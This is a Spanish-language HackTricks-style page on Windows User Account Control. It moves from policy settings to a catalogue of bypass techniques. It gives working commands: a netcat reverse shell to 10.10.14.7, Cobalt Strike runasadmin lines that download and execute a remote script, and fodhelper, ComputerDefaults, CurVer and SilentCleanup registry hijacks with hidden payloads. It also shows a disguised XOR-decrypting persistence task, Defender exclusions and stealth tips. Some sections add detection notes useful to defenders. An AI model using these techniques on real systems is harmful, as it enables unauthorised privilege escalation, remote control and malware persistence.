# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Control de cuentas de usuario

{{#include ../../banners/hacktricks-training.md}}

## UAC

[El Control de cuentas de usuario (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) es una característica que permite **solicitar consentimiento para actividades con privilegios elevados**. Las aplicaciones tienen distintos niveles de `integrity`, y un programa con un **nivel alto** puede realizar tareas que **podrían poner en peligro el sistema**. Cuando UAC está habilitado, las aplicaciones y tareas siempre **se ejecutan en el contexto de seguridad de una cuenta que no es de administrador** , a menos que un administrador autorice explícitamente que estas aplicaciones o tareas tengan acceso al sistema con nivel de administrador para ejecutarse. Es una característica práctica que protege a los administradores de cambios involuntarios, pero no se considera un límite de seguridad.<sup>[[2]](#references)</sup>

Para obtener más información sobre los niveles de integridad:


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

Cuando UAC está habilitado, un usuario administrador recibe 2 tokens: un token de usuario estándar para realizar acciones habituales con integridad media y otro con privilegios de administrador.

En esta [página](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) se explica en detalle cómo funciona UAC e incluye el proceso de inicio de sesión, la experiencia del usuario, y la arquitectura de UAC.<sup>[[2]](#references)</sup> Los administradores pueden usar directivas de seguridad para configurar el funcionamiento de UAC según las necesidades de su organización a nivel local (mediante secpol.msc), o configurar e implementar la directiva mediante objetos de directiva de grupo (GPO) en un entorno de dominio de Active Directory. La configuración se explica en detalle [aquí](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings). Hay 10 configuraciones de directiva de grupo que se pueden establecer para UAC. La siguiente tabla ofrece más detalles:

| Configuración de directiva de grupo                                                                                                                                                                                                                                                                                                                                                           | Clave del Registro                | Configuración predeterminada                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [Control de cuentas de usuario: modo de aprobación de administrador para la cuenta de administrador integrada](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0` (Deshabilitado)                                             |
| [Control de cuentas de usuario: comportamiento del mensaje de elevación para administradores en modo de aprobación de administrador](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5` (Solicitar consentimiento para archivos binarios que no sean de Windows en el escritorio seguro) |
| [Control de cuentas de usuario: comportamiento del mensaje de elevación para usuarios estándar](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1` (Solicitar credenciales en el escritorio seguro)         |
| [Control de cuentas de usuario: detectar instalaciones de aplicaciones y solicitar elevación](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1` (Habilitado; deshabilitado de forma predeterminada en Enterprise)           |
| [Control de cuentas de usuario: elevar solo los ejecutables que estén firmados y validados](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0` (Deshabilitado)                                             |
| [Control de cuentas de usuario: elevar solo las aplicaciones UIAccess instaladas en ubicaciones seguras](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1` (Habilitado)                                              |
| [Control de cuentas de usuario: ejecutar a todos los administradores en el modo de aprobación de administrador](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1` (Habilitado)                                              |
| [Control de cuentas de usuario: permitir que las aplicaciones UIAccess soliciten elevación sin usar el escritorio seguro](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0` (Deshabilitado)                                             |
| [Control de cuentas de usuario: cambiar al escritorio seguro al solicitar la elevación](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1` (Habilitado)                                              |
| [Control de cuentas de usuario: virtualizar los errores de escritura en archivos y el Registro en ubicaciones por usuario](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1` (Habilitado)                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Directivas para instalar software en Windows

Las **directivas de seguridad local** ("secpol.msc" en la mayoría de los sistemas) están configuradas de forma predeterminada para **impedir que los usuarios que no son administradores instalen software**. Esto significa que, aunque un usuario que no sea administrador pueda descargar el instalador de tu software, no podrá ejecutarlo sin una cuenta de administrador.

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>Claves del Registro para obligar a UAC a solicitar elevación

Como usuario estándar sin derechos de administrador, puedes asegurarte de que UAC **solicite credenciales a la cuenta «estándar»** cuando intente realizar ciertas acciones. Esta acción requeriría modificar ciertas **claves del Registro**, para lo cual necesitas permisos de administrador, a menos que exista un **método para eludir UAC** o que el atacante ya haya iniciado sesión como administrador.

Aunque el usuario pertenezca al grupo de **Administradores** , estos cambios obligan al usuario a **volver a introducir las credenciales de su cuenta** para realizar acciones administrativas.

**En la práctica, esto solo resulta útil si ya tienes un token con privilegios elevados, un método para eludir UAC o una configuración incorrecta que te permita cambiar estas claves; de lo contrario, se bloqueará la propia escritura en el Registro.**

Las claves y entradas del Registro que debes cambiar son las siguientes (con sus valores predeterminados entre paréntesis):

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

Esto también se puede hacer manualmente mediante la herramienta Directiva de seguridad local. Una vez realizados los cambios, las operaciones administrativas solicitan al usuario que vuelva a introducir sus credenciales.

### <span class="translation-source-anchor" id="note"></span>Nota

**El Control de cuentas de usuario no es un límite de seguridad.** Por lo tanto, los usuarios estándar no pueden salir de sus cuentas y obtener derechos de administrador sin aprovechar una vulnerabilidad de elevación local de privilegios.

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>Pedir a un usuario «acceso completo al equipo»

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>Privilegios de UAC

- El modo protegido de Internet Explorer usa comprobaciones de integridad para impedir que los procesos con un nivel de integridad alto (como los navegadores web) accedan a datos con un nivel de integridad bajo (como los archivos temporales de Internet). Esto se logra ejecutando el navegador con un token de baja integridad. Cuando el navegador intenta acceder a datos almacenados en la zona de baja integridad, el sistema operativo comprueba el nivel de integridad del proceso y permite el acceso según corresponda. Esta característica ayuda a impedir que los ataques de ejecución remota de código accedan a datos confidenciales del sistema.
- Cuando un usuario inicia sesión en Windows, el sistema crea un token de acceso que contiene una lista de los privilegios del usuario. Los privilegios se definen como la combinación de los derechos y las capacidades de un usuario. El token también contiene una lista de las credenciales del usuario, que se usan para autenticarlo en el equipo y en los recursos de la red.

### <span class="translation-source-anchor" id="autoadminlogon"></span>Inicio de sesión automático

Para configurar Windows de modo que inicie sesión automáticamente con un usuario específico al arrancar, establece la **clave del Registro `AutoAdminLogon`**. Esto resulta útil en entornos de quiosco o para realizar pruebas. Úsalo solo en sistemas seguros, ya que la contraseña queda expuesta en el Registro.

Establece las siguientes claves con el Editor del Registro o mediante `reg add`:

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = nombre de usuario
  - `DefaultPassword` = contraseña

Para volver al comportamiento de inicio de sesión normal, establece `AutoAdminLogon` en 0.

## <span class="translation-source-anchor" id="uac-bypass"></span>Omisión de UAC

> [!TIP]
> Ten en cuenta que, si tienes acceso gráfico a la víctima, omitir la UAC es muy sencillo, ya que basta con hacer clic en «Sí» cuando aparezca el aviso de la UAC

La omisión de la UAC es necesaria en la siguiente situación: **la UAC está activada, el proceso se ejecuta en un contexto de integridad media y el usuario pertenece al grupo de administradores**.

Es importante señalar que **es mucho más difícil omitir la UAC cuando está configurada en el nivel de seguridad más alto (Siempre) que cuando está en cualquiera de los otros niveles (Predeterminado).**

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>Triaje rápido desde un shell de integridad media

Antes de intentar una omisión, confirma que estás en el escenario adecuado y relaciona la compilación del host con métodos que se sabe que funcionan:

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

Notas prácticas:
- Si `EnableLUA=0`, no necesitas omitirla: cualquier token de administrador puede solicitar directamente un nivel de integridad alto.
- `ConsentPromptBehaviorAdmin=2` o `5` es el escenario habitual para las omisiones basadas en autoelevación o COM.
- `Always Notify` eleva el nivel de dificultad, pero aun así debes probar la compilación exacta en lugar de dar por sentado que fallará: UACME sigue registrando algunos métodos `AlwaysNotify compatible` en compilaciones modernas de Windows.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>UAC deshabilitado

Si UAC ya está deshabilitado (`ConsentPromptBehaviorAdmin` es **`0`**), puedes **ejecutar una shell inversa con privilegios de administrador** (nivel de integridad alto) usando algo como:

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>Elusión de UAC mediante duplicación de tokens

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>RPC local + objeto de depuración reutilizable

La interfaz RPC local de AppInfo `201ef99a-7fa0-444c-9399-19ba84f12a1a` puede crear un proceso con la depuración habilitada. Los procesos creados mediante depuración en el mismo subproceso comparten el objeto de depuración del subproceso; un evento de depuración de creación incluye un identificador de proceso con acceso completo, aunque el propio resultado de RPC solo conceda acceso limitado. Esto convierte la reutilización de objetos de depuración en un mecanismo de UAC para un miembro del grupo Administradores con nivel de integridad medio.<sup>[[11]](#references)[[12]](#references)</sup>

Una cadena práctica es:<sup>[[11]](#references)[[12]](#references)</sup>

1. Llama al método RPC local (directamente o mediante `NdrAsyncClientCall`) para crear un proceso sacrificial no elevado con la depuración habilitada.
2. Consulta `ProcessDebugObjectHandle` con `NtQueryInformationProcess`, sepáralo con `NtRemoveProcessDebug`, conserva el objeto y termina el proceso sacrificial.
3. Usa la misma interfaz RPC para crear un proceso de elevación automática de confianza y, a continuación, asocia el objeto guardado con el subproceso que realiza la llamada mediante `DbgUiSetThreadDebugObject`.
4. Llama a `WaitForDebugEvent` y toma el identificador de proceso de `CREATE_PROCESS_DEBUG_EVENT`; duplícalo con `NtDuplicateObject` antes de continuar.
5. Proporciona el identificador duplicado a `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)` e inicia la carga útil con una estructura de información de inicio extendida. De este modo, se reutiliza el contexto del proceso elevado y se proporciona al proceso secundario una relación de proceso principal que parece legítima.

Busca la secuencia breve, no solo el binario de elevación automática: creación de procesos mediante RPC local de AppInfo, consultas de `ProcessDebugObjectHandle`, separación/reasociación del depurador, un evento inmediato de depuración de creación, duplicación de identificadores, y un proceso secundario cuyo proceso principal registrado no coincide con el proceso que realizó las API de creación.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>«Elusión» de UAC **muy** básica (acceso completo al sistema de archivos)

Si tienes una shell con un usuario que pertenece al grupo Administradores, puedes **montar el recurso compartido C$** mediante SMB (sistema de archivos) en una nueva unidad local y tendrás **acceso a todo el sistema de archivos** (incluso a la carpeta principal de Administrador).

> [!WARNING]
> **Parece que este truco ya no funciona**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>Elusión de UAC con Cobalt Strike

Las técnicas de Cobalt Strike solo funcionarán si UAC no está configurado con su nivel máximo de seguridad

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

**Empire** y **Metasploit** también incluyen varios módulos para **eludir** **UAC**.

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>Interfaces COM elevadas (`ICMLuaUtil` / `CMSTPLUA`)

Los objetos COM de elevación automática siguen siendo una vía práctica para UAC en las compilaciones modernas. UACME sigue registrando `ICMLuaUtil` como funcional en las ramas actuales de Windows, y las herramientas ofensivas continúan adaptando `CMSTPLUA` mediante la combinación de un proceso de escritorio interactivo, ejecución de 64 bits y, a veces, suplantación del PEB/proceso antes de invocar el moniker de elevación COM.<sup>[[3]](#references)</sup>

Consejos prácticos:
- Prefiere un proceso de **64 bits** en la **sesión interactiva** del usuario (normalmente `explorer.exe` o un proceso secundario suyo).
- Si falla un shell sin procesar, vuelve a intentarlo desde una implementación BOF / UACME en lugar de usar un envoltorio `CreateProcess` ingenuo.
- Espera que la ejecución secundaria se produzca en un **proceso independiente con privilegios elevados**; muchos BOF no elevan el beacon actual en el mismo proceso.

### KRBUACBypass

Documentación y herramienta en [https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass)

### <span class="translation-source-anchor" id="uac-bypass-exploits"></span>Exploits para eludir UAC

[**UACME**](https://github.com/hfiref0x/UACME) es una colección de técnicas para eludir UAC. Compílalo con Visual Studio o MSBuild; la compilación crea varios ejecutables (por ejemplo, `Source\Akagi\output\x64\Debug\Akagi.exe`), así que selecciona el método adecuado para la compilación objetivo.<sup>[[3]](#references)</sup>\
Ten cuidado: algunos métodos para eludir UAC inician programas visibles o muestran avisos que pueden alertar al usuario.<sup>[[3]](#references)</sup>

UACME indica la **versión de compilación a partir de la cual empezó a funcionar cada técnica**.<sup>[[3]](#references)</sup> Puedes buscar una técnica que afecte a tus versiones:

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

Además, en [esta](https://en.wikipedia.org/wiki/Windows_10_version_history) página puedes obtener la versión de Windows `1607` a partir de los números de compilación.

Un flujo de trabajo práctico consiste en **identificar la compilación del host** primero y ejecutar después únicamente el método correspondiente:

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- `WinPwnage` compara rápidamente la compilación local con sus métodos UAC conocidos, lo que resulta útil para descartar enseguida las PoC que no sirven.<sup>[[4]](#references)</sup>
- `UACME` sigue siendo el mejor catálogo público para asociar un método para eludir UAC con una compilación específica. La versión 3.7.1 añadió los métodos 83–85, mientras que la versión anterior volvió a probar los métodos existentes con **Windows 11 25H2**; consulta de nuevo la tabla de métodos y las notas de la versión en lugar de dar por sentado que una PoC antigua sigue funcionando sin cambios.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>Cadenas WNF/UIAccess compatibles con Always Notify (UACME 3.7.1)

`Always Notify` no elimina todos los métodos para eludir UAC. UACME 3.7.1 implementa tres nuevos métodos x64 que combinan el estado del entorno/protocolo controlado por el usuario con el comportamiento de tareas programadas elevadas o de UIAccess, y marca todos como compatibles con `AlwaysNotify compatible`:<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent:** redirige `SystemRoot` para que el `\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask` activado por WNF haga que `taskhostw.exe` con privilegios elevados cargue lateralmente `unifiedconsent.dll`. UACME lo registra desde la compilación 19041 de Windows 10.
- **84 — TabTip:** usa la misma primitiva de variable de entorno con UIAccess `TabTip.exe`, que carga `windows.storage.dll`, `ApplicationTargetedFeatureDatabase.dll` o `rsaenh.dll` según la compilación; luego, aprovecha el contexto UIAccess de alta integridad resultante. UACME lo registra desde Windows 8.1 / Server 2016.
- **85 — Narrator:** secuestra el protocolo `feedback-hub` del usuario, controla Narrator con `Alt+CapsLock+F` y, después, inicia una copia modificable de `osk.exe` que carga lateralmente `OskSupport.dll`. Requiere un escritorio interactivo y está registrado desde Windows 10 1809 / Server 2019.

Después de compilar las unidades de carga útil y Akagi según la documentación de UACME, invoca el número del método correspondiente (el comando opcional tiene como valor predeterminado `cmd.exe`):

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

Los métodos 84 y 85 dependen de UIAccess y de la interacción con el escritorio, así que no esperes que funcionen sin cambios desde la sesión 0 o un shell de servicio no interactivo. Los tres manipulan el estado del entorno/protocolo y preparan DLL; inspecciona la implementación y elimina esos artefactos después de las pruebas.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Anulación del cargador WebView2 de Quick Assist (Notificar siempre)

En el UAC clásico, la interfaz firmada `QuickAssist.exe` con UIAccess puede iniciarse sin un aviso de consentimiento, incluso con **Notificar siempre**. Su cargador WebView2 acepta la anulación `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder` por usuario, con un valor de cadena `QuickAssist.exe` que apunta a la carpeta elegida. Si esa carpeta contiene una DLL maliciosa en `EBWebView\x64\EmbeddedBrowserWebView.dll` (o `x86` en una compilación de 32 bits), la DLL se carga dentro del proceso UIAccess de alta integridad. Esto **todavía no es un token de administrador**: para obtener privilegios de administrador, hay que pivotar a un proceso existente de alta integridad con una ventana en el mismo escritorio, o iniciar una tarea elevada accesible que cree uno, mediante el [flujo de trabajo de enlace de ventanas y manipulación de identificadores de proceso de UIAccess](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape).<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

El PoC original empaqueta la DLL de WebView2 y el recurso de versión, escribe la anulación temporal, inicia `ms-quick-assist:` y después elimina sus artefactos. Compile el PoC y su DLL de ejemplo; después, pruébelos desde una sesión de cliente interactiva con Quick Assist y WebView2 instalados. El método **81** de UACME es otra implementación. No dé por hecho que esto funciona en las compilaciones actuales de **Protección del administrador** : Microsoft cambió los inicios de UIAccess para que usen un token de administrador en la sombra filtrado, eliminando el requisito previo de que el perfil de usuario sea compartido para esta anulación del cargador.<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>Elusión de UAC – fodhelper.exe (secuestro del registro)

El binario de confianza `fodhelper.exe` se eleva automáticamente en las versiones modernas de Windows. Al iniciarse, consulta la siguiente ruta del registro por usuario sin validar el verbo `DelegateExecute`. Insertar allí un comando permite que un proceso de integridad media (con un usuario miembro del grupo Administradores) inicie un proceso de integridad alta sin mostrar un aviso de UAC.

Ruta del registro que consulta fodhelper:
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>Pasos en PowerShell (configura la carga útil y luego actívala)</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- Funciona cuando el usuario actual pertenece al grupo Administradores y el nivel de UAC es el predeterminado o permisivo (no «Notificar siempre» con restricciones adicionales).
- Usa la ruta `sysnative` para iniciar PowerShell de 64 bits desde un proceso de 32 bits en Windows de 64 bits.
- La carga útil puede ser cualquier comando (PowerShell, cmd o la ruta de un archivo EXE). Para mantener la discreción, evita las interfaces que muestran avisos.

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>Activador `ComputerDefaults.exe` para el mismo controlador `ms-settings`

`ComputerDefaults.exe` resuelve la misma asociación `ms-settings\Shell\Open\command` por usuario que `fodhelper.exe`.<sup>[[13]](#references)[[14]](#references)</sup> Tras establecer el comando predeterminado y el valor vacío `DelegateExecute` indicado arriba, usa `Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"` como activador alternativo; no repitas la configuración del registro.<sup>[[13]](#references)[[14]](#references)</sup> Siguen aplicándose los requisitos previos de administrador con integridad media y de directiva de UAC indicados arriba en las notas sobre `fodhelper.exe`.<sup>[[2]](#references)[[3]](#references)</sup> UACME incluye este activador desde Windows 10 RS4 (compilación 17134), así que verifícalo en la compilación objetivo.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>Variante de secuestro de CurVer/extensión (solo HKCU)

Muestras recientes que abusan de `fodhelper.exe` evitan `DelegateExecute` y, en su lugar, **redirigen el ProgID `ms-settings`** mediante el valor `CurVer` por usuario. El binario con elevación automática sigue resolviendo el controlador bajo `HKCU`, por lo que no se necesita un token de administrador para insertar las claves:<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

Una vez elevado, el malware suele **desactivar los avisos futuros** estableciendo `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` en `0`, y luego aplica otras técnicas para evadir las defensas (por ejemplo, `Add-MpPreference -ExclusionPath C:\ProgramData`) y recrea mecanismos de persistencia para ejecutarse con integridad alta. Una tarea de persistencia típica guarda en disco un **script de PowerShell cifrado con XOR** y lo descifra y ejecuta en memoria cada hora:<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

Esta variante también limpia el programa descargador y deja solo las cargas útiles preparadas, por lo que la detección depende de supervisar el **secuestro de `CurVer`**, la manipulación de `ConsentPromptBehaviorAdmin`, la creación de exclusiones de Defender o las tareas programadas que descifran PowerShell en memoria.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>Elusión de UAC mediante la tarea `SilentCleanup` (`HKCU\Environment\windir`)

`SilentCleanup` inicia `cleanmgr.exe` con los privilegios más altos y expande `%windir%` a partir del entorno del usuario. Si controlas `HKCU\Environment\windir`, puedes redirigir esa expansión a un comando arbitrario y obtener integridad alta sin un diálogo de consentimiento.<sup>[[8]](#references)</sup> Aun así, vale la pena probar este método en las compilaciones recientes porque UACME mantiene activa la técnica y el seguimiento reciente de incidencias indica que Windows 11 24H2 quizá solo requiera pequeños ajustes en las comillas.<sup>[[3]](#references)</sup>

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

Si la tarea entrecomilla la ruta en esa compilación, vuelve a intentarlo con una carga útil que termine en comillas (por ejemplo, `cmd.exe"`). Después de las pruebas, limpia siempre `HKCU\Environment\windir`.

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>Más métodos para eludir UAC

Muchos bypasses clásicos de UAC que se aprovechan de flujos de interfaz, objetos COM o la interacción con el escritorio requieren una **sesión interactiva completa** con la víctima; a menudo no basta con un shell común `nc.exe` o un servicio que se ejecute en la **sesión 0** .

A menudo puedes resolverlo usando una sesión de **meterpreter** . Migra a un **proceso** cuyo valor de **sesión** sea **1**:

![Apunta ms-settings a una extensión personalizada (.thm) y asocia esa extensión a nuestra carga útil - Más bypass de UAC: Puedes hacerlo usando una sesión de meterpreter. Migra a un proceso cuyo valor de sesión...](<../../images/image (863).png>)

(_explorer.exe_ debería funcionar)

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>Bypass de UAC con interfaz gráfica

Si tienes acceso a una **interfaz gráfica, basta con aceptar la solicitud de UAC** cuando aparezca; en realidad, no necesitas un bypass técnico. Por lo tanto, obtener una sesión con interfaz gráfica suele bastar para sortear los obstáculos prácticos que añade UAC.

Además, si obtienes una sesión de interfaz gráfica que alguien estaba usando (posiblemente mediante RDP), habrá **algunas herramientas que se ejecutarán como administrador** desde las que podrías **ejecutar** , por ejemplo, un **cmd** directamente **como administrador** sin que UAC vuelva a solicitar confirmación, como [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif). Esto puede ser un poco más **sigiloso**.

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>Bypass de UAC por fuerza bruta ruidoso

Si el ruido no supone un problema, una herramienta como [**ForceAdmin**](https://github.com/Chainski/ForceAdmin) puede solicitar repetidamente la elevación hasta que el usuario la acepte.

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>Tu propio bypass: metodología básica para el bypass de UAC

